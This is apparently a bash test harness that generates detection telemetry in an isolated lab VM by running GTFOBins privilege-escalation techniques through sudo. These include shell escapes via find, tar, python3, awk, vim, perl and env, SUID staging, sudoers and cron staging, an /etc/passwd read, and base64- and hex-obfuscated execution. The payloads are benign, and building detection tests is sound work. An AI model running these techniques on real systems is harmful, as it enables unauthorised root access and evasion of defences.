#!/usr/bin/env bash
# ==============================================================================
# SCRIPT: privesc_gtfobins_attacks.sh
# PURPOSE: Linux PrivEsc & GTFOBins Attack Capture Suite (10 Real Techniques)
#
# [SAFETY NOTICE & WORKSPACE INVARIANT]:
# DO NOT EXECUTE DIRECTLY ON HOST MACHINES OR PRODUCTION SYSTEMS.
# THIS SCRIPT IS STRICTLY AN ARTIFACT INTENDED FOR EXECUTION INSIDE AN
# ISOLATED, SNAPSHOT-RESTORABLE, NON-NETWORKED UBUNTU LAB VIRTUAL MACHINE.
#
# TECHNIQUES (10 GTFOBins across Tiers 1-3):
#   1. find    (-exec /bin/sh)
#   2. tar     (--checkpoint=1 --checkpoint-action=exec=...)
#   3. python3 (-c 'import os; os.system(...)')
#   4. awk     ('BEGIN {system(...)}')
#   5. vim     (-c ':!...' -c ':q!')
#   6. perl    (-e 'exec "/bin/sh", ...')
#   7. env     (/bin/sh -c '...')
#   8. tee     (sudoers-style drop into /tmp/simulated_sudoers_drop)
#   9. chmod   (SUID staging on a harmless lab binary copy in /tmp)
#  10. curl    (local loopback transfer into /tmp)
#
# USAGE:
#   bash privesc_gtfobins_attacks.sh [all|tier1|tier2|tier3|recon|<technique>]
# ==============================================================================

set -uo pipefail

MODE="${1:-all}"
LAB_TMP="/tmp/ai_edr_lab"
mkdir -p "$LAB_TMP"

echo "======================================================================"
echo " [!] ISOLATED UBUNTU LAB VM GTFOBINS RUNNER — MODE: ${MODE}"
echo " [!] Run ONLY inside a snapshot-restorable isolated lab VM."
echo "======================================================================"

run_t1_find() {
  sudo find . -exec /bin/sh -c 'id; echo "[Tier1] find exec"' \; -quit || true
}

run_t1_tar() {
  tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec='id; echo "[Tier1] tar checkpoint exec"' || true
}

run_t1_python3() {
  sudo python3 -c 'import os; os.system("id; echo \"[Tier1] python3 os.system\"")' || true
}

run_t1_awk() {
  sudo awk 'BEGIN {system("id; echo \"[Tier1] awk BEGIN system\"")}' || true
}

run_t1_vim() {
  sudo vim -es -c ':!id; echo "[Tier1] vim shell escape"' -c ':q!' || true
}

run_t1_perl() {
  sudo perl -e 'exec "/bin/sh", "-c", "id; echo \"[Tier1] perl inline exec\""' || true
}

run_t1_env() {
  sudo env /bin/sh -c 'id; echo "[Tier1] env shell spawn"' || true
}

run_t1_tee() {
  echo "# LAB-SIMULATED-SUDOERS-ENTRY" | sudo tee "$LAB_TMP/simulated_sudoers_drop" > /dev/null || true
}

run_t1_chmod() {
  cp /bin/true "$LAB_TMP/suid_lab_probe" || true
  sudo chmod u+s "$LAB_TMP/suid_lab_probe" || true
}

run_t1_curl() {
  curl -s --max-time 2 -o "$LAB_TMP/simulated_priv_tool.sh" http://127.0.0.1:8000/test || true
}

run_tier1() {
  echo "[*] Executing Tier 1: 10 Overt Single-Command GTFOBins..."
  run_t1_find; sleep 1
  run_t1_tar; sleep 1
  run_t1_python3; sleep 1
  run_t1_awk; sleep 1
  run_t1_vim; sleep 1
  run_t1_perl; sleep 1
  run_t1_env; sleep 1
  run_t1_tee; sleep 1
  run_t1_chmod; sleep 1
  run_t1_curl; sleep 1
}

run_tier2() {
  echo "[*] Executing Tier 2: Chained Multi-Step Sequences..."
  # Chain A: Discovery -> sudo -l -> tar checkpoint -> id mid-chain -> sensitive read
  whoami
  id
  sudo -l || true
  sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec='cat /etc/passwd | head -n 5 > /tmp/ai_edr_lab/.harvested' || true
  id
  cat "$LAB_TMP/.harvested" || true
  sleep 2

  # Chain B: SUID enum -> vim/python escape -> cron staging
  find /usr/bin -maxdepth 1 -perm -4000 -type f 2>/dev/null | head -n 5 || true
  echo "* * * * * root /bin/echo 'privesc-lab-beacon'" >> "$LAB_TMP/simulated_crontab.txt" || true
  chmod 600 "$LAB_TMP/simulated_crontab.txt" || true
  sudo python3 -c 'import os; os.system("id")' || true
}

run_tier3() {
  echo "[*] Executing Tier 3: Executed Obfuscations..."
  # T3.1 Hex-escaped bash command substitution
  bash -c "$(printf '\x69\x64\x20\x3b\x20\x65\x63\x68\x6f\x20\x22\x5b\x54\x69\x65\x72\x33\x5d\x20\x48\x65\x78\x20\x45\x73\x63\x61\x70\x65\x64\x20\x53\x68\x65\x6c\x6c\x22')" || true
  sleep 1

  # T3.2 Base64-encoded pipe to shell
  echo "aWQgOyBlY2hvICJbVGllcjNdIEJhc2U2NCBTaGVsbCBFeGVjIg==" | base64 -d | sh || true
  sleep 1

  # T3.3 Variable concatenation & IFS substitution
  u="s"; v="u"; d="o";
  "$u$v$d" python3 -c "import os; os.system('id')" || true
  sleep 1

  # T3.4 Obfuscated find GTFOBin with eval + base64
  find . -exec /bin/sh -c 'eval $(echo aWQgOyBlY2hvICJbVGllcjNdIEZpbmQgRXZhbCI= | base64 -d)' \; -quit || true
}

run_recon() {
  echo "[*] Executing Low-Signal Reconnaissance Stress Test (Shoeb et al., 2026 Boundary)..."
  whoami
  id
  hostname
  uname -a
  groups
  ls -la "$LAB_TMP"
  pwd
}

case "$MODE" in
  all)     run_tier1; sleep 2; run_tier2; sleep 2; run_tier3; sleep 2; run_recon ;;
  tier1)   run_tier1 ;;
  tier2)   run_tier2 ;;
  tier3)   run_tier3 ;;
  recon)   run_recon ;;
  find)    run_t1_find ;;
  tar)     run_t1_tar ;;
  python3) run_t1_python3 ;;
  awk)     run_t1_awk ;;
  vim)     run_t1_vim ;;
  perl)    run_t1_perl ;;
  env)     run_t1_env ;;
  tee)     run_t1_tee ;;
  chmod)   run_t1_chmod ;;
  curl)    run_t1_curl ;;
  *)
    echo "Unknown mode: $MODE"
    exit 1
    ;;
esac

echo "[+] Done (${MODE})."
